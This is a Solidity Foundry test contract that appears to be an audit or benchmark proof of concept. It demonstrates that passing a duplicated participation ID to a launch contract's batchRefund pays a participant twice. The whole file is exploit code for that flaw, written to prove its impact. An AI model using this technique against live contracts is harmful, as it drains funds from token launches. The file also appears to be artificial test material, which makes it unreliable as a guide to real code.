// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L06_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 cost = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);

        vm.startPrank(user1);
        currency.approve(address(launch), cost);
        launch.participate(req, sig);
        vm.stopPrank();

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        _attacker(operator);
        _victim(user1);
        _measureToken(address(currency));

        bytes32[] memory ids = new bytes32[](2);
        ids[0] = testLaunchParticipationId;
        ids[1] = testLaunchParticipationId;

        uint256 beforeBal = currency.balanceOf(user1);
        vm.prank(operator);
        try launch.batchRefund(testLaunchGroupId, ids) {} catch {}
        uint256 afterBal = currency.balanceOf(user1);

        assertEq(afterBal - beforeBal, cost * 2, "expected double refund from duplicate ids");
    }
}
